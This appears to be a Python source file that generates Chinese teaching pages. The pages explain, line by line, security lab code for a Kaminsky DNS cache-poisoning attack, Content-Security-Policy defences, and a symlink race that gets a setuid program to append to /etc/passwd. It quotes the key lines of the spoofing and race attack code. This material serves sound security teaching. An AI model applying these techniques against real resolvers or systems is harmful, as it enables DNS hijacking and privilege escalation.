  {table([
    ('<code>NAME = "aaaaa.example.com"</code>', '随机 5 字母域名占位（C 程序会改前 5 个字母）。', '每次换一个不存在的子域，迫使本地 DNS 向上游查询，才能进入 Kaminsky 窗口。'),
    ('<code>TARGET = "10.9.0.53"</code>', '伪造应答的目标=本地 DNS 服务器。', '这就是要投毒的递归 DNS。'),
    ('<code>ip = IP(dst=TARGET, src = "1.2.3.4", chksum=0)</code>', '目的固定本地 DNS；源 IP 目前是占位 1.2.3.4，C 程序按当前 NS 地址改；<code>chksum=0</code> 让校验和留待重算。', '源 IP 必须对应真正的权威服务器地址，否则本地 DNS 不会接受；模板保留可改。'),
    ('<code>udp = UDP(dport=33333, sport=53, chksum=0)</code>', 'DNS 查询的本地 DNS 源端口 33333、DNS 源端口 53；UDP 校验和置 0。', '实验里本地 DNS 的出站查询固定源端口 33333（真实世界这是随机化的安全点）；<code>chksum=0</code> 避免模板重算。'),
    ('<code>qd = DNSQR(qname=NAME)</code>', '问题区的查询名。', 'C 程序会通过偏移改前 5 个字母，所以这里先放占位。'),
    ('<code>ns = DNSRR(rrname="example.com", type="NS", rdata="ns.attacker32.com", ttl=259200)</code>', '推荐（referral）记录：example.com 的 NS 指向攻击者；TTL 3 天。', '这条 Authority 记录会被 BIND 当作委派缓存，而不是普通答案。'),
    ('<code>DNS(id=0xAAAA, aa=0, rd=0, qr=1, qdcount=1, ancount=0, nscount=1, arcount=0, qd=qd, ns=ns)</code>', '<code>id=0xAAAA</code> 占位事务 ID；<code>qr=1</code>、<code>ancount=0</code>（没有 Answer）、<code>nscount=1</code>（只有 Authority NS）、<code>aa=0</code>（不是权威答案，是委派）。', 'BIND 9.16 会忽略“带 Answer 的正向应答里附带的 Authority”；必须用 <code>ancount=0, aa=0, nscount=1</code> 的 referral 形式才能投毒。'),
    ('<code>pkt = ip / udp / dns; open("ip_resp.bin", "wb").write(bytes(pkt))</code>', '叠层并序列化成二进制模板文件；<code>bytes(pkt)</code> 把 Scapy 对象变成字节串。', 'C 程序读入这个模板，在每次发送前只改源 IP、id、qname。'),
  ])}

  <h4 class="deep-h">attack.c · 第 25–37、90–106 行：主循环与并发</h4>
  {snippet('lab13-dns-spoofing/code/attack.c', 25, 37)}
  {snippet('lab13-dns-spoofing/code/attack.c', 90, 106)}
  {table([
    ('<code>#define SPOOF_PER_REQUEST 300</code>', '预处理器宏：每个请求发 300 轮伪造应答。', '用数量换命中率：一次正确 guess 的概率很低，所以每个随机查询都发很多次；300 是实验经验值，不是协议规定。'),
    ('<code>static const char *NS[] = {{ ... }}</code>', '字符串指针数组，列出 example.com 当前的权威 NS 地址；<code>NS_COUNT</code> 由 <code>sizeof(NS)/sizeof(NS[0])</code> 算出。', '源 IP 必须来自这些地址集合；authoritative NS 会更换，所以实验前要 <code>dig NS example.com</code> 核对，不能照抄旧讲义 IP。'),
    ('<code>srand(time(NULL))</code>（第 68 行）', '用当前时间做伪随机数种子。', '让每次运行生成的随机 5 字母名不同；配合 <code>rand()</code>。'),
    ('<code>char a[26] = "abcdefghijklmnopqrstuvwxyz"; name[k] = a[rand() % 26];</code>', '<code>rand() % 26</code> 取 0–25 的索引，从字母表挑随机小写字母；循环 5 次得到 5 字母 name。', '每一轮换一个不存在的子域名，绕过/撑爆缓存并触发新的上游查询。'),
    ('<code>send_dns_request(ip_req, n_req, name)</code>', '先把模板的问题名改成该随机 name，再发请求给本地 DNS。', '让本地 DNS 发出一个新的出站查询，打开竞态窗口。'),
    ('<code>for (int j=0; j &lt; SPOOF_PER_REQUEST; j++) ... transaction_id++</code>', '内层重复 300 次；每次对 NS 列表里的每个地址发一个应答，<code>transaction_id</code> 自增。', '并发猜 16 位 txid；发送越快、覆盖越大，越可能抢先收到正确应答。'),
  ])}

  <h4 class="deep-h">attack.c · 第 110–137 行：偏移 41 / 12 / 28 怎么改</h4>
  {snippet('lab13-dns-spoofing/code/attack.c', 110, 137)}
  {table([
    ('<code>memcpy(ip_req + 41, name, 5)</code>', '<code>memcpy(目的地址, 源地址, 字节数)</code>：从 name 复制 5 个字节到 <code>ip_req</code> 偏移 41 的位置。', '偏移 41 是 DNS Question 的 QNAME 的 5 字母首标签起点：DNS 从 28 开始，12 字节头到 40；40 是标签长度，41 开始才是这 5 个字母。'),
    ('<code>int ip = (int)inet_addr(src_ip)</code>', '<code>inet_addr("a.b.c.d")</code> 把点分十进制 IPv4 转成 32 位网络字节序整数；强制转 int 后 <code>memcpy(ip_resp+12, &amp;ip, 4)</code> 写到 IP 头源地址。', 'IP 头里源地址在偏移 12（0 版本/IHL、1 TOS、2–3 长度、4–5 ID、6–7 分片、8 TTL、9 协议、10–11 校验和，随后 12–15 源地址）。'),
    ('<code>iph-&gt;iph_chksum = 0</code>', '把 IPv4 头校验和清 0。', '源 IP 改了，旧校验和不再匹配；让内核（三层）或稍后的 <code>ip_csum()</code>（二层）重算。'),
    ('<code>memcpy(ip_resp + 41, name, 5)</code>', '和请求一样改 5 字母 qname。', '应答里的 Question 必须和请求完全一致，本地 DNS 才会匹配。'),
    ('<code>unsigned short id = htons(transaction_id)</code>', '<code>htons</code> = host to network short：把 16 位整数从主机字节序（x86 小端）转成网络字节序（大端）；<code>unsigned short</code> 是 16 位。', 'DNS 事务 ID 在报文里是 2 字节网络序；<code>memcpy(ip_resp+28, &amp;id, 2)</code> 写到偏移 28（20 IP + 8 UDP=28，DNS 头首字段）。'),
    ('<code>send_raw_packet(ip_resp, n_resp)</code>', '把改好的模板包发出去。', '函数在第 208 行；会根据是否传入网卡走二层或三层。'),
  ])}
  <p class="deep-note"><strong>为什么没有“偏移 64”：</strong>旧版攻击可能在一个带 Answer 的模板里改答案数据；现在生成的是 referral，<code>ancount=0</code>，根本没有 Answer 段，所以少了那个字段。你只要改 12（源 IP）、28（txid）、41（qname）这 3 处。</p>

  <h4 class="deep-h">attack.c · 第 208–247 行：三层 vs 二层发送</h4>
  {snippet('lab13-dns-spoofing/code/attack.c', 208, 247)}
  {table([
    ('<code>if (g_pkt &gt;= 0)</code>', '<code>g_pkt</code> 是全局 AF_PACKET socket 描述符；只有在命令行传了网卡名、<code>init_packet_socket</code> 成功后才 ≥0。', '传了网卡参数走“二层注入”；没有走原始 IP socket“三层发送”。'),
    ('<code>ip-&gt;iph_chksum = ip_csum(...)</code>', '调用自己写的 Internet 校验和函数，把返回值写回 IP 头。', 'AF_PACKET 直接发以太帧，内核不会再替这个包算 IP 校验和；不算就会在接收端被丢弃。'),
    ('<code>udp[6]=0; udp[7]=0; ... udp_csum(...)</code>', 'UDP 校验和字段在 UDP 头偏移 6–7；计算前先清零，再调用含伪首部（IP 源/目的、协议、UDP 长度）的 <code>udp_csum()</code>，写回 2 字节。', 'UDP 校验和包含伪首部，源 IP 改了也必须重算；二层发送绕过内核，必须手工算。'),
    ('<code>memset(frame, 0xff, 6)</code> / <code>frame[6..11]</code> / <code>frame[12..13]=0x08,0x00</code>', '以太帧：前 6 字节目的 MAC（这里是广播 FF:FF:FF:FF:FF:FF），接下来 6 字节源 MAC；接下来 2 字节 EtherType 0x0800 表示后面是 IPv4。', '二层注入需要自己补以太头；目的广播方便在网桥上被接收；<code>memcpy(frame+14, buffer, pkt_size)</code> 才装 IP 包。'),
    ('<code>send(g_pkt, frame, pkt_size + 14, 0)</code>', '通过 AF_PACKET socket 直接发帧；发送长度=IP 包长度+14 字节以太头。', '这条路径绕开 IP 路由/NAT 对源端口的改写；所以需要自己算校验和。'),
    ('<code>socket(AF_INET, SOCK_RAW, IPPROTO_RAW)</code> / <code>setsockopt(IP_HDRINCL)</code> / <code>sendto</code>', '三层路径：创建 IPv4 raw socket；<code>IP_HDRINCL</code> 告诉内核“IP 头我已经造好了”（不添加/覆盖关键字段）；<code>sendto</code> 按目标 IP 发出。', '三层路径由内核负责 IP 路由和 IP 校验和；源 IP 仍是我们模板里写的值（IP_HDRINCL 允许自行构造头）。'),
  ])}
  <p class="deep-note"><strong>BIND 9.16 实测注记：</strong>referral 应答要 <code>ancount=0</code>、<code>aa=0</code>、只有 Authority 的 NS；另外二层模式必须自己算 IP 和 UDP 校验和，三层模式不能删模板里的 <code>chksum=0</code>——C 程序改源 IP 后要留给内核重算。权威 NS 地址也要先 <code>dig NS example.com</code> 核对。</p>
</div>
'''


DEEP['lab05'] = f'''
<div class="deep-section">
  <h3 class="deep-title">逐行语法 / 参数拆解</h3>
  <p class="deep-intro">这部分更像“配置语法”而不是程序逻辑：CSP 是 HTTP 响应头里的一个字符串，Apache 用 <code>Header set</code> 加，PHP 用 <code>header()</code> 加。每条指令 <code>default-src ...; script-src ...</code> 里的分号和引号必须看准。</p>

  <h4 class="deep-h">apache_csp.conf · 第 1–18 行：三个 VirtualHost 的区别</h4>
  {snippet('lab05-xss-attack/code/task7/apache_csp.conf', 1, 18)}
  {table([
    ('<code>&lt;VirtualHost *:80&gt;</code> / <code>ServerName www.example32a.com</code>', '虚拟主机：监听本机所有地址的 80 端口；ServerName 是访问这个站点的 Host。', '三个站点 <code>32a</code>（无 CSP）、<code>32b</code>（Apache 加 CSP）、<code>32c</code>（PHP 加 CSP）构成对照实验。'),
    ('<code>DocumentRoot /var/www/csp</code>', '这个站点的网页根目录。', '同一个网页目录可以换不同 CSP 头来比较 area1–6。'),
    ('<code>Header set Content-Security-Policy "..."</code>', 'Apache 的 <code>mod_headers</code> 指令：在 HTTP 响应里增加/设置头，头的名字是 Content-Security-Policy，双引号里是策略值。', '浏览器收到这个响应头后才执行 CSP；只写在 HTML 里不算。'),
    ('<code>default-src \'self\';</code>', 'CSP 默认规则：没有单独指定的资源类型都只允许同源（<code>\'self\'</code> 包括同协议、域名、端口）；分号分隔指令。', '给个安全底线；如果 script-src 不写，脚本会继承 default-src，只许同源。'),
    ('<code>script-src \'self\' *.example70.com *.example60.com</code>', '专门管脚本的指令：允许同源脚本、example70.com 的任意子域、example60.com 的任意子域；* 是通配符。', '这解释了为什么 area5/6 的外部脚本可以加载；把两个域加入白名单后测试项才显示 OK。'),
    ('<code>script-src</code> 里没有 <code>\'unsafe-inline\'</code>', '策略中没有允许内联脚本的关键字。', '因此不带 nonce 的内联 <code>&lt;script&gt;</code> 默认被阻止（32b 中很多 area 显示 Failed）。不要把 unsafe-inline 当修复。'),
  ])}
  <p class="deep-note"><strong>CSP 的读法：</strong>先看有没有 <code>script-src</code>；如果只看 script，外链脚本是否在 <code>'self'</code> 或域名白名单里，内联脚本是否有匹配的 nonce/hash，或者是否误放了 <code>'unsafe-inline'</code>。CSP 是纵深防御，不是 SQLi/XSS 输出编码的替代。</p>

  <h4 class="deep-h">task7/phpindex.php · 第 1–12 行：动态生成带 nonce 的 CSP</h4>
  {snippet('lab05-xss-attack/code/task7/phpindex.php', 1, 12)}
  {table([
    ('<code>$cspheader = "Content-Security-Policy:". "default-src ..." . "script-src ..."</code>', 'PHP 的 <code>.</code> 是字符串连接；把“头名:”和多个指令拼成一个完整响应头字符串，赋给变量 <code>$cspheader</code>。', '用 PHP 可以在每次请求里生成不同的 nonce，而不是写死 Apache 配置。'),
    ('<code>\'nonce-111-111-111\' \'nonce-222-222-222\'</code>', 'CSP 的 nonce 源语法：<code>nonce-随机值</code> 放在引号内，且要与页面中 script 标签的 <code>nonce="..."</code> 一致，脚本才被允许。', '两个 nonce 分别放行 area1、area2（以及对应外链/内联测试）；area3 没有匹配 nonce，仍被 block。'),
    ('<code>*.example70.com *.example60.com</code>', '域名白名单：这些域（含子域）的外部脚本可加载。', '与 Apache 版的 32b 白名单一致；这两个域的外部脚本被允许。'),
    ('<code>header($cspheader);</code>', 'PHP 的 <code>header()</code> 把字符串作为 HTTP 响应头发出去。', '必须在输出 HTML 内容之前调用，否则可能已发送 headers。'),
    ('<code>include "index.html";</code>', '把 csp 测试页的 HTML 包含进来输出。', 'nonce 值要写在对应的 <code>&lt;script nonce=...&gt;</code> 上；页面由 include 引入后才有测试区块。'),
  ])}
</div>
'''


DEEP['lab11'] = f'''
<div class="deep-section">
  <h3 class="deep-title">逐行语法 / 参数拆解</h3>
  <p class="deep-intro">这个实验的关键是 C 的权限检查：<code>access()</code> 用真实用户 ID（RUID），<code>fopen()</code> 用有效用户 ID（EUID）。<code>!access(fn, W_OK)</code> 表示“检查允许写入”，不是“无权限”。</p>

  <h4 class="deep-h">vulp.c · 第 7–20 行：检查与使用之间的时间窗口</h4>
  {snippet('lab11-race-condition/code/vulp.c', 7, 20)}
  {table([
    ('<code>char *fn = "/tmp/XYZ"</code>', '字符指针，指向要操作的文件路径 <code>/tmp/XYZ</code>。', '固定路径便于攻击者把符号链接放在那里；不是传参，也不能控变量。'),
    ('<code>char buffer[60]</code>', '大小为 60 字节的字符数组，保存用户输入。', '下一行限制读多少，防溢出。'),
    ('<code>scanf("%50s", buffer)</code>', '<code>scanf</code> 按格式读标准输入；<code>%50s</code> 读一个不含空白的字符串，最多 50 个字符，后面自动加 NUL；<code>buffer</code> 以指针传递。', '50 < 60−1，给数组留空间。若写 <code>%s</code> 不设上限，长输入会溢出 buffer；本实验重点不在溢出。'),
    ('<code>if (!access(fn, W_OK))</code>', '<code>access(path, mode)</code> 检查当前进程的真实用户 ID 对文件是否有 mode 权限；<code>W_OK</code> 表示写；成功返回 0，失败 -1。前面的 <code>!</code> 把 0 变 true——所以“检查可写成功”才进入 if。', 'vulp 是 setuid-root：RUID 是普通用户 seed，所以 access 按普通用户判断；这就是第 14 行检查的含义。'),
    ('<code>fp = fopen(fn, "a+")</code>', '<code>fopen(path, mode)</code> 打开文件，返回 FILE*；<code>"a+"</code> 表示追加更新（读写，写入总在末尾，文件不存在就创建）。', 'fopen 按进程的<strong>有效用户 ID</strong>（EUID，setuid root）打开。攻击者只要在这两行之间把 /tmp/XYZ 从 /dev/null 换成 /etc/passwd，就能让 root 写 passwd。'),
    ('<code>fwrite("\\n", sizeof(char), 1, fp)</code> / <code>fwrite(buffer, sizeof(char), strlen(buffer), fp)</code>', '<code>fwrite(ptr, size, count, fp)</code> 往文件写 count 个 size 字节的元素。第一行写 1 字节换行；第二行写 strlen(buffer) 个 1 字节。', '把用户输入以 root 权限追加进目标文件。'),
    ('<code>fclose(fp)</code>', '关闭 FILE*，刷新缓冲。', '文件操作结束。'),
  ])}

  <h4 class="deep-h">attack.c · 第 6–11 行：在符号链接之间来回切换</h4>
  {snippet('lab11-race-condition/code/attack.c', 6, 11)}
  {table([
    ('<code>while (1)</code>', '无限循环，持续切换。', '争取在 access() 和 fopen() 的两条指令之间命中。'),
    ('<code>unlink("/tmp/XYZ")</code>', '<code>unlink(path)</code> 删除目录项（对符号链接就删链接本身）。', '切换的链接必须先删旧项；否则 symlink 会报 EEXIST。'),
    ('<code>symlink("/dev/null", "/tmp/XYZ")</code>', '<code>symlink(target, linkpath)</code> 新建符号链接：/tmp/XYZ → /dev/null。', '让 check 看到“可写”；seed 对 /dev/null 有写权限，access(fn,W_OK) 返回成功。'),
    ('<code>usleep(100)</code>', '停止 100 微秒（=0.1 毫秒）。', '给 vulp 的 access() 一个窗口；太长/太短会影响命中率。不断循环都试。'),
    ('<code>symlink("/etc/passwd", "/tmp/XYZ")</code>', '把链接切到目标高权限文件 /etc/passwd。', '若切换发生在 check 之后、fopen 之前，fopen 就以 root 身份打开 /etc/passwd；随后写入的新用户行可以创建 UID 0 账户。'),
    ('<code>unlink(...); symlink(...);</code> 配对', '删除→重定向，再删除→切回；两对交替。', '这就是 TOCTOU：Time-of-Check（access）和 Time-of-Use（fopen）之间的状态被换掉了。'),
  ])}

  <h4 class="deep-h">vulp_sleep.c · 第 15–17 行：把窗口放大</h4>
  {snippet('lab11-race-condition/code/vulp_sleep.c', 15, 21)}
  <p class="deep-lead"><code>sleep(10)</code> 的参数是秒；在 <code>access()</code> 成功后、<code>fopen()</code> 前插入 10 秒。这个文件只是教学演示，真实程序不会这么写；目的是让你稳定地看到攻击者能在窗口内切换链接。</p>
</div>
'''
